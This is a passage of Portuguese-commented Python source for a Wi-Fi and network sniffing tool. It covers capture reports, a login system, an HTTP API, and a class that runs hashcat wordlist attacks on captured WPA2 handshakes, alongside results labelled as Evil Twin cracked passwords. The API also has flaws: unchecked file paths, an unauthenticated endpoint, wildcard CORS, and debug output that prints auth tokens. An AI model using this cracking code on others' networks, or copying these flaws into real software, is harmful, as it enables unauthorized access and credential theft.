    cust = {"arquivo": str(pcap) if pcap else None, "tamanho_bytes": None, "sha256": None, "md5": None,
            "observacao": ""}
    if pcap and Path(pcap).exists():
        stt = Path(pcap).stat()
        cust["tamanho_bytes"] = stt.st_size
        if estado in ("capturando", "iniciando", "parando") and not finalizada:
            cust["observacao"] = "hash calculado automaticamente ao PARAR a escuta (arquivo ainda está sendo gravado)"
        else:
            chave = (str(pcap), stt.st_size, stt.st_mtime_ns)
            if cache_hash is not None and cache_hash.get("chave") == chave:
                cust["sha256"], cust["md5"] = cache_hash["sha256"], cache_hash["md5"]
            else:
                cust["sha256"], cust["md5"] = _hash_arquivo(pcap)
                if cache_hash is not None:
                    cache_hash.update({"chave": chave, "sha256": cust["sha256"], "md5": cust["md5"]})
            cust["observacao"] = "hash do arquivo pcap original da sessão (cadeia de custódia)"
    else:
        cust["observacao"] = "nenhum arquivo pcap associado a esta sessão"
    sev = collections.Counter(a["severidade"] for a in alertas)
    por_tipo = collections.OrderedDict()
    for a in alertas:
        e = por_tipo.setdefault(a["tipo"], {"tipo": a["tipo"], "severidade": a["severidade"], "mitre_attack": a.get("mitre_attack", ""), "quantidade": 0})
        e["quantidade"] += 1
    ordem_sev = {"ALTA": 0, "MEDIA": 1, "BAIXA": 2}
    dur = round((ult - ini), 3) if ini else 0
    meta = {
        "ferramenta": f"{NOME_APP} v{VERSAO}", "gerado_em": agora_iso(), "host": socket.gethostname(),
        "situacao": "completa" if finalizada else "parcial (escuta em andamento)",
        "origem": "arquivo pcap" if info.get("arquivo_pcap") else "escuta ao vivo",
        "interface": info.get("interface"), "linktype": info.get("linktype"), "linktype_nome": info.get("linktype_nome", ""),
        "filtro_bpf": info.get("filtro_bpf") or "", "filtro_bpf_efetivo": info.get("filtro_bpf_efetivo", info.get("filtro_bpf") or ""),
        "inicio_escuta": info.get("inicio"), "fim_escuta": info.get("fim"),
        "primeiro_pacote": fmt_ts(ini) if ini else None, "ultimo_pacote": fmt_ts(ult) if ult else None,
        "duracao_s": dur, "pacotes": total, "bytes": nbytes, "descartados_kernel": descartados,
        "pasta_sessao": str(pasta) if pasta else None,
        "alvo_mac": alvo, "descartados_por_alvo": desc_alvo,
        "alvo_filtro_kernel": info.get("alvo_filtro_kernel", "") if alvo else "",
        "restrito_ao_alvo": bool(alvo),
    }
    d = {
        "metadados": meta,
        "custodia": cust,
        "protocolos": {"camada_mais_alta": [{"protocolo": k, "pacotes": v, "percentual": round(100 * v / total, 2) if total else 0} for k, v in protos],
                       "transporte": [{"protocolo": k, "pacotes": v} for k, v in transp],
                       "rede": [{"protocolo": k, "pacotes": v} for k, v in rede]},
        "conversas_ip": [{"endpoint_a": a, "endpoint_b": b, "pacotes": v[0], "bytes": v[1]} for (a, b), v in convs],
        "macs": [{"mac": m, "fabricante": fabricante(m), "tipo": tipo_mac(m), "quadros": n} for m, n in macs],
        "fabricantes": [{"fabricante": f, "macs_distintos": n} for f, n in fabs],
        "portas": [{"porta": pt, "servico": servico(pt) if isinstance(pt, int) else "", "pacotes": n} for pt, n in portas],
        "dns": col["dns"], "http": col["http"],
        "tls": {"clientes": col["tls_clientes"], "servidores": col["tls_servidores"]},
        "banners": col["banners"], "dhcp": col["dhcp"],
        "wifi": {"redes": col["wifi_redes"], "probes": col["wifi_probes"]},
        "eapol": col["eapol"],
        "credenciais": creds,
        # ✅ FIX #8: Incluir senhas quebradas do Evil Twin na LEITURA FINAL
        "senhas_quebradas": list(_SENHAS_QUEBRADAS),
        "alertas": {"total": len(alertas), "por_severidade": {k: sev.get(k, 0) for k in ("ALTA", "MEDIA", "BAIXA")},
                    "por_tipo": sorted(por_tipo.values(), key=lambda x: (ordem_sev.get(x["severidade"], 9), -x["quantidade"])),
                    "lista": [{k: a.get(k) for k in ("timestamp", "severidade", "tipo", "mensagem", "origem", "destino", "mitre_attack", "pacote_id")}
                              for a in alertas[:2000]]},
    }
    d["contadores"] = {
        "pacotes": total, "bytes": nbytes, "protocolos": len(protos), "ips_unicos": ips_unicos, "macs": len(c["macs"]),
        "conversas_ip": len(st.conversas), "dns_nomes": len(col["dns"]), "http_requisicoes": len(col["http"]),
        "tls_sni": len({x["sni"] for x in col["tls_clientes"] if x["sni"]}), "banners": len(col["banners"]),
        "dhcp_clientes": len(col["dhcp"]), "wifi_redes": len(col["wifi_redes"]), "wifi_probes": len(col["wifi_probes"]),
        "eapol_handshakes": len(col["eapol"]), "eapol_completos": sum(1 for e in col["eapol"] if e["completo"]),
        "credenciais": len(creds), "senhas_quebradas": len(_SENHAS_QUEBRADAS),  # ✅ FIX #8: Contar senhas quebradas
        "alertas": len(alertas),
    }
    return d


def _secoes_tabelas(d):
    j = lambda xs: ", ".join(map(str, xs or []))
    return [
        ("conversas", "Conversas IP (por bytes)", ["endpoint_a", "endpoint_b", "pacotes", "bytes"],
         [[x["endpoint_a"], x["endpoint_b"], x["pacotes"], x["bytes"]] for x in d["conversas_ip"]]),
        ("macs", "MACs mais ativos e fabricantes", ["mac", "fabricante", "tipo", "quadros"],
         [[x["mac"], x["fabricante"], x["tipo"], x["quadros"]] for x in d["macs"]]),
        ("portas", "Portas de destino mais usadas", ["porta", "servico", "pacotes"],
         [[x["porta"], x["servico"], x["pacotes"]] for x in d["portas"]]),
        ("dns", "Consultas DNS únicas", ["nome", "tipo", "protocolo", "consultas", "rcode", "respostas", "clientes"],
         [[x["nome"], x["tipo"], x["protocolo"], x["consultas"], x["rcode"], j(x["respostas"]), j(x["clientes"])] for x in d["dns"]]),
        ("http", "Requisições HTTP (hosts / URLs)", ["primeiro", "origem", "destino", "metodo", "host", "caminho", "user_agent", "vezes"],
         [[x["primeiro"], x["origem"], x["destino"], x["metodo"], x["host"], x["caminho"], x["user_agent"], x["vezes"]] for x in d["http"]]),
        ("tls", "TLS Client Hello (SNI / JA3)", ["sni", "servidor", "clientes", "versao_max", "versoes_suportadas", "alpn", "ja3_hash", "vezes"],
         [[x["sni"], x["servidor"], j(x["clientes"]), x["versao_max"], j(x["versoes_suportadas"]), j(x["alpn"]), x["ja3_hash"], x["vezes"]] for x in d["tls"]["clientes"]]),
        ("tls_servidores", "TLS Server Hello (versão / cifra)", ["servidor", "versao_negociada", "cifra", "ja3s_hash", "vezes"],
         [[x["servidor"], x["versao_negociada"], x["cifra"], x["ja3s_hash"], x["vezes"]] for x in d["tls"]["servidores"]]),
        ("banners", "Banners SSH / FTP / SMTP", ["protocolo", "servidor", "banner", "primeiro"],
         [[x["protocolo"], x["servidor"], x["banner"], x["primeiro"]] for x in d["banners"]]),
        ("dhcp", "Clientes DHCP (hostnames)", ["mac", "fabricante", "hostname", "vendor_class", "ip", "mensagens"],
         [[x["mac"], x["fabricante"], x["hostname"], x["vendor_class"], x["ip"], j(x["mensagens"])] for x in d["dhcp"]]),
        ("wifi", "Redes Wi-Fi vistas (modo monitor)", ["ssid", "bssid", "fabricante", "canal_rede", "canal_estimado", "ouvida_nos_canais", "seguranca", "sinal_dbm", "sinal_max_dbm", "beacons", "quadros", "dados_cripto", "estacoes"],
         [[x["ssid"], x["bssid"], x["fabricante"], x["canal_rede"], "sim" if x["canal_estimado"] else "não", j(x["ouvida_nos_canais"]), x["seguranca"], x["sinal_dbm"], x["sinal_max_dbm"], x["beacons"], x["quadros"], x["dados_cripto"], len(x["estacoes"])] for x in d["wifi"]["redes"]]),
        ("wifi_probes", "Probe Requests (redes procuradas por estações)", ["estacao", "fabricante", "ssids_procurados", "quadros"],
         [[x["estacao"], x["fabricante"], j(x["ssids_procurados"]), x["quadros"]] for x in d["wifi"]["probes"]]),
        ("eapol", "Handshakes EAPOL (WPA 4-way)", ["bssid", "ssid", "estacao", "mensagens", "completo", "quadros", "primeiro", "ultimo"],
         [[x["bssid"], x["ssid"], x["estacao"], j(x["mensagens"]), "SIM" if x["completo"] else "não", x["quadros"], x["primeiro"], x["ultimo"]] for x in d["eapol"]]),
        ("credenciais", "Credenciais em texto claro (mascaradas)", ["timestamp", "tipo", "protocolo", "origem", "destino", "valor_mascarado", "pacote_id"],
         [[x["timestamp"], x["tipo"], x["protocolo"], x["origem"], x["destino"], x["valor_mascarado"], x["pacote_id"]] for x in d["credenciais"]]),
        # ✅ FIX #8: Adicionar seção de senhas quebradas para export CSV/TXT
        ("senhas_quebradas", "Senhas Quebradas (Evil Twin — Opção A/B)", ["timestamp", "bssid", "ssid", "senha", "metodo", "tempo_segundos"],
         [[x["timestamp"], x["bssid"], x["ssid"], x["senha"], x["metodo"], x["tempo_segundos"]] for x in d.get("senhas_quebradas", [])]),
        ("alertas", "Alertas de segurança", ["timestamp", "severidade", "tipo", "mitre_attack", "origem", "destino", "mensagem", "pacote_id"],
         [[x["timestamp"], x["severidade"], x["tipo"], x["mitre_attack"] or "", x["origem"], x["destino"], x["mensagem"], x["pacote_id"]] for x in d["alertas"]["lista"]]),
    ]


def leitura_texto(d):
    m, cu, ct = d["metadados"], d["custodia"], d["contadores"]
    bar = "=" * 110
    out = [bar, f"  {NOME_APP.upper()} v{VERSAO} — LEITURA FINAL", bar,
           f"Gerado em : {m['gerado_em']}   |   Situação: {m['situacao'].upper()}", ""]
    if m.get("alvo_mac"):
        out += [f"*** DADOS RESTRITOS AO ALVO MAC: {', '.join(m['alvo_mac'])} — {m['descartados_por_alvo']} pacotes de outros MACs descartados (não contados nem gravados) ***", ""]
    out += ["[1] METADADOS DA CAPTURA", "-" * 110]
    for k, rot in (("origem", "Origem"), ("interface", "Interface"), ("linktype_nome", "Linktype"), ("filtro_bpf", "Filtro BPF"),
                   ("filtro_bpf_efetivo", "Filtro efetivo"), ("inicio_escuta", "Início da escuta"), ("fim_escuta", "Fim da escuta"),
                   ("primeiro_pacote", "Primeiro pacote"), ("ultimo_pacote", "Último pacote"), ("duracao_s", "Duração (s)"),
                   ("pacotes", "Pacotes"), ("bytes", "Bytes"), ("descartados_kernel", "Descartados (kernel)"), ("pasta_sessao", "Pasta da sessão"),
                   ("alvo_mac", "Alvo MAC"), ("descartados_por_alvo", "Descartados pelo alvo"),
                   ("alvo_filtro_kernel", "Filtro kernel do alvo"), ("host", "Host"), ("ferramenta", "Ferramenta")):
        v = m.get(k)
        if isinstance(v, list):
            v = ", ".join(v) or "(nenhum — sem restrição)"
        if k == "linktype_nome":
            v = f"{m.get('linktype')} - {v}"
        out.append(f"  {rot:<22}: {v if v not in (None, '') else '-'}")
    out += ["", "[2] CADEIA DE CUSTÓDIA", "-" * 110,
            f"  Arquivo pcap          : {cu['arquivo'] or '-'}",
            f"  Tamanho (bytes)       : {cu['tamanho_bytes'] if cu['tamanho_bytes'] is not None else '-'}",
            f"  SHA-256               : {cu['sha256'] or '-'}",
            f"  MD5                   : {cu['md5'] or '-'}",
            f"  Observação            : {cu['observacao']}", ""]
    out += ["[3] CONTADORES", "-" * 110] + [f"  {ROTULOS_CONTADORES.get(k, k):<22}: {v}" for k, v in ct.items()] + [""]
    out += ["[4] DISTRIBUIÇÃO POR PROTOCOLO", "-" * 110]
    pr = d["protocolos"]["camada_mais_alta"]
    out.append(_tabela([[x["protocolo"], x["pacotes"], f"{x['percentual']}%"] for x in pr], ["Protocolo", "Pacotes", "%"]) if pr else "  (nenhum)")
    tr = d["protocolos"]["transporte"]
    if tr:
        out += ["", "  Transporte: " + ", ".join(f"{x['protocolo']}={x['pacotes']}" for x in tr)]
    out.append("")
    n = 5
    for chave, titulo, cab, linhas in _secoes_tabelas(d):
        out += [f"[{n}] {titulo.upper()}  ({len(linhas)})", "-" * 110]
        out.append(_tabela([[("-" if v in (None, "") else v) for v in ln] for ln in linhas[:500]], cab) if linhas else "  (nenhum registro)")
        if len(linhas) > 500:
            out.append(f"  ... (+{len(linhas) - 500} registros no JSON/CSV)")
        if chave == "alertas" and d["alertas"]["por_tipo"]:
            out += ["", "  Resumo por tipo:"] + [f"    [{x['severidade']:<5}] {x['tipo']} ×{x['quantidade']}  (MITRE {x['mitre_attack'] or '-'})" for x in d["alertas"]["por_tipo"]]
        out.append("")
        n += 1
    out += [bar, "  Leitura obtida somente por escuta passiva. Uso restrito a redes próprias ou com autorização formal.", bar]
    return "\n".join(out)


def leitura_csv(d):
    buf = io.StringIO()
    w = csv.writer(buf, quoting=csv.QUOTE_MINIMAL)
    m, cu = d["metadados"], d["custodia"]
    w.writerow(["#tabela", "metadados"])
    w.writerow(["campo", "valor"])
    for k, v in list(m.items()) + [("pcap_arquivo", cu["arquivo"]), ("pcap_sha256", cu["sha256"]), ("pcap_md5", cu["md5"]),
                                   ("pcap_tamanho_bytes", cu["tamanho_bytes"])]:
        w.writerow([k, "; ".join(v) if isinstance(v, list) else ("" if v is None else v)])
    w.writerow([])
    w.writerow(["#tabela", "protocolos"])
    w.writerow(["protocolo", "pacotes", "percentual"])
    for x in d["protocolos"]["camada_mais_alta"]:
        w.writerow([x["protocolo"], x["pacotes"], x["percentual"]])
    for chave, _titulo, cab, linhas in _secoes_tabelas(d):
        w.writerow([])
        w.writerow(["#tabela", chave])
        w.writerow(cab)
        for ln in linhas:
            w.writerow(["" if v is None else v for v in ln])
    return "﻿" + buf.getvalue()


# =============================================================================
#  SERVIDOR HTTP / API
# =============================================================================


class Autenticacao:
    def __init__(self, usuario, senha, validade_h=24):
        self.usuario = usuario
        self.sal = secrets.token_bytes(16)
        self.hash = hashlib.pbkdf2_hmac("sha256", senha.encode(), self.sal, 200_000)
        self.sessoes = {}
        self.falhas = collections.defaultdict(lambda: [0, 0.0])
        self.validade = validade_h * 3600
        self.trava = threading.Lock()

    def login(self, usuario, senha, ip):
        with self.trava:
            f = self.falhas[ip]
            if f[0] >= 5 and time.time() - f[1] < 60:
                raise PermissionError("Muitas tentativas. Aguarde 60 segundos.")
        h = hashlib.pbkdf2_hmac("sha256", (senha or "").encode(), self.sal, 200_000)
        ok = hmac.compare_digest(h, self.hash) and hmac.compare_digest((usuario or "").encode(), self.usuario.encode())
        with self.trava:
            if not ok:
                f = self.falhas[ip]
                f[0] = f[0] + 1 if time.time() - f[1] < 300 else 1
                f[1] = time.time()
                return None
            self.falhas.pop(ip, None)
            tok = secrets.token_urlsafe(32)
            self.sessoes[tok] = time.time() + self.validade
            return tok

    def valido(self, tok):
        if not tok:
            return False
        with self.trava:
            exp = self.sessoes.get(tok)
            if exp and exp > time.time():
                return True
            self.sessoes.pop(tok, None)
            return False

    def logout(self, tok):
        with self.trava:
            self.sessoes.pop(tok, None)

    def gerar_novo_token(self, tok_antigo):
        """Gera novo token a partir de um token válido"""
        with self.trava:
            if not tok_antigo or tok_antigo not in self.sessoes:
                return None
            # Revogar token antigo
            self.sessoes.pop(tok_antigo, None)
            # Gerar novo token
            novo_tok = secrets.token_urlsafe(32)
            self.sessoes[novo_tok] = time.time() + self.validade
            return novo_tok


# =============================================================================
#  PARALELIZAÇÃO DE WORDLISTS — AGENTE WL-2
# =============================================================================

class ParallelWordlistCracker:
    """Realiza cracking de WPA2/WPA3 com múltiplas wordlists em paralelo"""

    def __init__(self, num_workers=None, wordlist_manager=None, timeout_por_wordlist=3600):
        self.num_workers = num_workers or max(2, os.cpu_count() or 2)
        self.wl_manager = wordlist_manager or WordlistManager()
        self.timeout_por_wordlist = timeout_por_wordlist
        self.resultado_queue = queue.Queue()
        self.workers = []
        self.lock_resultado = threading.Lock()
        self.resultado_encontrado = False
        self.stats = {
            "wordlists_testadas": [],
            "tempo_inicio": None,
            "tempo_resultado": None,
            "wordlist_vencedora": None,
            "speedup": 1.0
        }

    def crack_com_multiplas_wordlists(self, caminho_handshake, wordlists_nomes, logger=None):
        """
        Testa múltiplas wordlists em paralelo contra um handshake WPA2/WPA3

        Args:
            caminho_handshake: arquivo .cap do handshake (caminho absoluto)
            wordlists_nomes: lista de nomes de wordlists ["rockyou", "fasttrack", ...]
            logger: logger opcional para debug

        Returns:
            dict com chaves:
                - sucesso: bool
                - senha: str (a senha encontrada ou None)
                - wordlist: str (qual wordlist encontrou)
                - tempo_total: float
                - workers_parados: int
                - stats: dict com detalhes

        Raises:
            ValueError: se arquivo não existe ou wordlist inválida
            FileNotFoundError: se hashcat não está instalado
        """
        if not Path(caminho_handshake).exists():
            raise ValueError(f"Arquivo de handshake não encontrado: {caminho_handshake}")

        # Verificar disponibilidade do hashcat
        if shutil.which("hashcat") is None and shutil.which("hashcat.bin") is None:
            raise FileNotFoundError("hashcat não está instalado ou não está no PATH")

        self.stats["tempo_inicio"] = time.time()
        self.resultado_encontrado = False
        self.stats["wordlists_testadas"] = []

        # Validar wordlists
        wordlists_validas = []
        for wl in wordlists_nomes:
            caminho = self.wl_manager.carregar_wordlist(wl)
            if caminho and Path(caminho).exists():
                wordlists_validas.append((wl, caminho))
                self.stats["wordlists_testadas"].append(wl)
            elif logger:
                logger.warning(f"Wordlist '{wl}' não encontrada", extra=L("CRACK"))

        if not wordlists_validas:
            raise ValueError(f"Nenhuma wordlist válida encontrada. Disponíveis: {self.wl_manager.listar_wordlists_disponiveis()}")

        # Limpar fila e workers antigos
        while not self.resultado_queue.empty():
            try:
                self.resultado_queue.get_nowait()
            except queue.Empty:
                break
        self.workers = []

        # Criar threads workers (1 por wordlist)
        for wl_nome, wl_caminho in wordlists_validas:
            t = threading.Thread(
                target=self._worker_wordlist,
                args=(caminho_handshake, wl_nome, wl_caminho, logger),
                daemon=False,
                name=f"Worker-{wl_nome}"
            )
            t.start()
            self.workers.append(t)

        # Aguardar primeiro resultado com timeout
        resultado = None
        try:
            resultado = self.resultado_queue.get(timeout=self.timeout_por_wordlist)
            self.resultado_encontrado = True
            self.stats["tempo_resultado"] = time.time()
        except queue.Empty:
            self.stats["tempo_resultado"] = time.time()

        # Parar todos os workers
        workers_ativos = self._parar_workers()

        # Calcular estatísticas
        tempo_total = self.stats["tempo_resultado"] - self.stats["tempo_inicio"]
        speedup = tempo_total / max(0.1, (tempo_total / len(wordlists_validas)))
        self.stats["speedup"] = speedup

        if resultado:
            self.stats["wordlist_vencedora"] = resultado["wordlist"]

        return {
            "sucesso": resultado is not None,
            "senha": resultado.get("senha") if resultado else None,
            "wordlist": resultado.get("wordlist") if resultado else None,
            "tempo_total": tempo_total,
            "workers_parados": workers_ativos,
            "stats": self.stats,
            "wordlists_total": len(wordlists_validas)
        }

    def _worker_wordlist(self, caminho_handshake, wl_nome, wl_caminho, logger=None):
        """Worker thread que testa uma wordlist contra o handshake"""
        try:
            if self.resultado_encontrado:
                return

            if logger:
                logger.info(f"[{wl_nome}] Iniciando crack...", extra=L("CRACK"))

            # Encontrar o executável do hashcat
            hashcat_bin = shutil.which("hashcat") or shutil.which("hashcat.bin")
            if not hashcat_bin:
                if logger:
                    logger.error(f"[{wl_nome}] hashcat não encontrado", extra=L("CRACK"))
                return

            # Comando hashcat para WPA2 (-m 22000) ou WPA (-m 2500)
            # Usando -m 22000 (PMKID/WPA2 EAPOL frame) como padrão
            cmd = [
                hashcat_bin,
                "-m", "22000",          # WPA2-PBKDF2-PMKID+EAPOL ou WPA3
                "-a", "0",               # Ataque dicionário
                "-d", "1",               # Forçar GPU (Device #1)
                "-O",                    # Otimização de GPU
                "--workload-profile=4",  # Perfil máximo
                "--quiet",               # Output silencioso
                caminho_handshake,
                wl_caminho
            ]

            # Executar hashcat
            try:
                resultado = subprocess.run(
                    cmd,
                    capture_output=True,
                    timeout=self.timeout_por_wordlist,
                    text=True
                )

                # Logar stderr se houver erros (diagnóstico de GPU)
                if resultado.stderr:
                    stderr_lines = resultado.stderr.strip().split('\n')[:3]  # Primeiras 3 linhas
                    logger.debug(f"[{wl_nome}] Hashcat stderr: {' | '.join(stderr_lines)}", extra=L("CRACK")) if logger else None

                # Hashcat retorna 0 se encontrou, 1 se não encontrou, outros erros
                if resultado.returncode == 0:
                    # Extrair a senha da última linha
                    output = resultado.stdout.strip()
                    if output:
                        # Formato: BSSID:ESSID:MAC:senha ou similar
                        linhas = output.split('\n')
                        for linha in reversed(linhas):
                            if ':' in linha:
                                # Última coluna é geralmente a senha
                                partes = linha.split(':')
                                if len(partes) >= 2:
                                    senha = partes[-1].strip()
                                    if senha:
                                        with self.lock_resultado:
                                            if not self.resultado_encontrado:
                                                self.resultado_encontrado = True
                                                self.resultado_queue.put({
                                                    "wordlist": wl_nome,
                                                    "sucesso": True,
                                                    "senha": senha
                                                })
                                                if logger:
                                                    logger.info(f"[{wl_nome}] SENHA ENCONTRADA: {senha[:4]}***", extra=L("CRACK"))
                                        return

                    if logger:
                        logger.debug(f"[{wl_nome}] Crack bem-sucedido (output vazio)", extra=L("CRACK"))

                elif resultado.returncode == 1:
                    if logger:
                        logger.debug(f"[{wl_nome}] Nenhuma senha encontrada com esta wordlist", extra=L("CRACK"))
                elif resultado.returncode == 244:
                    # Hash parsing error - likely invalid .cap file format
                    if logger:
                        logger.warning(f"[{wl_nome}] Erro ao parsear hash (código 244) - arquivo .cap pode estar inválido", extra=L("CRACK"))
                else:
                    # Outros erros
                    if logger:
                        stderr_msg = resultado.stderr[:200] if resultado.stderr else "Sem detalhes"
                        logger.warning(f"[{wl_nome}] Hashcat retornou código {resultado.returncode}: {stderr_msg}", extra=L("CRACK"))

            except subprocess.TimeoutExpired:
                if logger:
                    logger.warning(f"[{wl_nome}] Timeout após {self.timeout_por_wordlist}s", extra=L("CRACK"))
            except Exception as e:
                if logger:
                    logger.error(f"[{wl_nome}] Erro ao executar hashcat: {e}", extra=L("CRACK"))

        except Exception as e:
            if logger:
                logger.error(f"[{wl_nome}] Erro em worker thread: {e}", extra=L("CRACK"))

    def _parar_workers(self):
        """Para todos os workers ativos"""
        ativos = 0
        for t in self.workers:
            if t.is_alive():
                ativos += 1
                # Dar um tempo para thread finalizar naturalmente
                t.join(timeout=2.0)
        return ativos


# =============================================================================
#  SESSION LOGGER - Logging completo de cada sessão
# =============================================================================


class SessionLogger:
    """Gerencia logs de sessão com timestamp em arquivo separado."""

    EMOJIS = {
        "inicio": "✅",
        "url": "🌐",
        "hash": "🔧",
        "usuario": "👤",
        "get": "👇",
        "post": "📤",
        "vpn_on": "🟢",
        "vpn_off": "🔴",
        "tor": "🧅",
        "firewall": "🔥",
        "mac": "🖥️",
        "ip": "🌍",
        "verificacao": "✓",
        "erro": "⚠️",
        "encerrado": "🔴",
    }

    def __init__(self, pasta_logs):
        """Inicializa logger de sessão."""
        self.pasta_logs = Path(pasta_logs)
        self.pasta_logs.mkdir(parents=True, exist_ok=True)

        # Cria arquivo de log com timestamp
        agora = datetime.now()
        timestamp = agora.strftime("%Y-%m-%d_%H-%M-%S")
        self.arquivo_sessao = self.pasta_logs / f"sessao_{timestamp}.log"

        # Cria arquivo de log para this session
        self.arquivo_sessao.touch()

        # Thread lock para evitar race conditions
        self.lock = threading.Lock()

    def _timestamp(self):
        """Retorna timestamp formatado."""
        return datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]

    def registrar(self, emoji_key, mensagem):
        """Registra evento no log com emoji e timestamp."""
        emoji = self.EMOJIS.get(emoji_key, "•")
        timestamp = self._timestamp()
        linha = f"[{timestamp}] {emoji} {mensagem}\n"

        with self.lock:
            try:
                with open(self.arquivo_sessao, "a", encoding="utf-8") as f:
                    f.write(linha)
            except Exception as e:
                print(f"[ERRO] Falha ao escrever log: {e}", file=sys.stderr)

    def listar_logs(self):
        """Lista todos os arquivos de log."""
        try:
            arquivos = []
            if self.pasta_logs.exists():
                for arq in sorted(self.pasta_logs.glob("sessao_*.log"), reverse=True):
                    stat = arq.stat()
                    arquivos.append({
                        "nome": arq.name,
                        "tamanho": stat.st_size,
                        "data": datetime.fromtimestamp(stat.st_mtime).isoformat(),
                        "caminho": str(arq)
                    })
            return arquivos
        except Exception as e:
            print(f"[ERRO] Falha ao listar logs: {e}", file=sys.stderr)
            return []

    def deletar_todos_logs(self):
        """Deleta todos os arquivos de log da sessão."""
        deletados = 0
        try:
            if self.pasta_logs.exists():
                for arq in self.pasta_logs.glob("sessao_*.log"):
                    try:
                        arq.unlink()
                        deletados += 1
                    except Exception as e:
                        print(f"[ERRO] Falha ao deletar {arq}: {e}", file=sys.stderr)
            return deletados
        except Exception as e:
            print(f"[ERRO] Falha ao deletar logs: {e}", file=sys.stderr)
            return 0


class App:
    def __init__(self, args, log, memlog):
        self.args = args
        self.log = log
        self.memlog = memlog
        self.an = Analisador(args.max_pacotes)
        self.cap = GerenciadorCaptura(self.an, args.pasta_base, log, args.verbose)
        self.cap.porta_web = args.porta
        self.auth = Autenticacao(args.usuario, args.senha)
        self.encerrando = False
        self.html = Path(__file__).resolve().with_name(ARQ_INTERFACE)
        # Proteção Mútua: controla qual operação está rodando (None, "brute_force", "evil_twin", "capturando")
        self.operacao_ativa = None
        self.lock_operacao = threading.Lock()
        # 📝 Session Logger - logs de cada sessão
        self.session_logger = SessionLogger(args.pasta_base / "logs")


class Handler(BaseHTTPRequestHandler):
    server_version = f"AnalisadorEscuta/{VERSAO}"
    sys_version = ""
    app: App = None

    # ----------------------------------------------------- infraestrutura
    def log_message(self, fmt, *a):
        msg = fmt % a
        msg = re.sub(r"token=[^&\s\"]+", "token=***", msg)
        self.app.log.debug(f"{self.client_address[0]} {msg}", extra=L("HTTP"))

    def _cab_comuns(self):
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Headers", "Authorization, Content-Type")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
        self.send_header("Access-Control-Expose-Headers", "Content-Disposition, X-Arquivo-Salvo")
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("Referrer-Policy", "no-referrer")
        self.send_header("Cache-Control", "no-store")

    def _json(self, obj, code=200):
        corpo = json.dumps(obj, ensure_ascii=False, default=str).encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(corpo)))
        self._cab_comuns()
        self.end_headers()
        self.wfile.write(corpo)

    def _erro(self, code, msg):
        self._json({"ok": False, "erro": msg}, code)

    def _corpo(self):
        n = int(self.headers.get("Content-Length") or 0)
        if n > 1_000_000:
            raise ValueError("corpo muito grande")
        if not n:
            return {}
        return json.loads(self.rfile.read(n).decode("utf-8") or "{}")

    def _token(self, qs):
        h = self.headers.get("Authorization", "")
        if h.startswith("Bearer "):
            return h[7:].strip()
        return (qs.get("token") or [""])[0]

    def do_OPTIONS(self):
        self.send_response(204)
        self._cab_comuns()
        self.end_headers()

    def do_GET(self):
        self._rota("GET")

    def do_POST(self):
        self._rota("POST")

    # ----------------------------------------------------- roteamento
    def _rota(self, metodo):
        url = urllib.parse.urlparse(self.path)
        caminho, qs = url.path.rstrip("/") or "/", urllib.parse.parse_qs(url.query)
        try:
            if metodo == "GET" and caminho in ("/", "/index.html", "/" + ARQ_INTERFACE):
                return self._interface()
            if metodo == "GET" and caminho == "/favicon.ico":
                self.send_response(204); self.end_headers(); return
            if metodo == "POST" and caminho == "/api/login":
                return self._login()
            # 🎨 DASHBOARD BUILDER - Servir arquivos estáticos
            if metodo == "GET" and caminho.startswith("/dashboard-builder/"):
                arquivo = caminho[1:]  # Remove primeira /
                caminho_arquivo = Path(__file__).resolve().parent / arquivo
                if caminho_arquivo.exists() and caminho_arquivo.is_file():
                    self.send_response(200)
                    if arquivo.endswith('.css'): self.send_header("Content-Type", "text/css")
                    elif arquivo.endswith('.js'): self.send_header("Content-Type", "text/javascript")
                    self.end_headers()
                    self.wfile.write(caminho_arquivo.read_bytes())
                    return
                return self._erro(404, f"Arquivo não encontrado: {arquivo}")
            if not caminho.startswith("/api/"):
                return self._erro(404, "Rota não encontrada")

            nome = caminho[5:]
            print(f"[DEBUG] _rota: caminho={caminho}, nome={nome}, metodo={metodo}")

            if nome.startswith("pacote/"):
                return self._pacote(nome.split("/", 1)[1])

            # status_vpn é endpoint ESPECIAL - sem autenticação
            if nome == "status_vpn":
                print(f"[DEBUG] _get_status_vpn - PULANDO AUTENTICAÇÃO")
                tok = None
                # Pula direto para a função sem verificação de token
                nome_normalizado = nome.replace("-", "_").replace("/", "_")
                fn = getattr(self, f"_{metodo.lower()}_{nome_normalizado}", None)
                if fn is None:
                    return self._erro(404, f"Endpoint desconhecido: {metodo} {caminho}")
                print(f"[DEBUG] Chamando {fn.__name__}...")
                return fn(qs) if metodo == "GET" else fn(self._corpo(), tok)

            # Outros endpoints PRECISAM de autenticação
            print(f"[DEBUG] Verificando autenticação para: {nome}")
            tok = self._token(qs)
            print(f"[DEBUG] tok obtido: {tok!r}")
            if not self.app.auth.valido(tok):
                print(f"[DEBUG] Token INVÁLIDO - retornando 401")
                return self._erro(401, "Não autenticado")
            print(f"[DEBUG] Token VÁLIDO - continuando")

            nome_normalizado = nome.replace("-", "_").replace("/", "_")
            print(f"[DEBUG] nome_normalizado={nome_normalizado}")
            fn = getattr(self, f"_{metodo.lower()}_{nome_normalizado}", None)
            print(f"[DEBUG] função encontrada: fn={fn}")
            if fn is None:
                return self._erro(404, f"Endpoint desconhecido: {metodo} {caminho}")
            return fn(qs) if metodo == "GET" else fn(self._corpo(), tok)
        except ErroFiltro as e:
            self._erro(400, f"Filtro inválido: {e}")
        except (ValueError, KeyError, json.JSONDecodeError) as e:
            self._erro(400, str(e))
        except RuntimeError as e:
            self._erro(409, str(e))
        except PermissionError as e:
            self._erro(429, str(e))
        except (BrokenPipeError, ConnectionResetError):
            pass
        except Exception as e:  # noqa: BLE001
            self.app.log.exception(f"Erro interno em {caminho}: {e}", extra=L("HTTP"))
            try:
                self._erro(500, f"Erro interno: {type(e).__name__}")
            except OSError:
                pass

    def _interface(self):
        try:
            corpo = self.app.html.read_bytes()
        except OSError:
            return self._erro(404, f"{ARQ_INTERFACE} não encontrado ao lado do servidor")
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
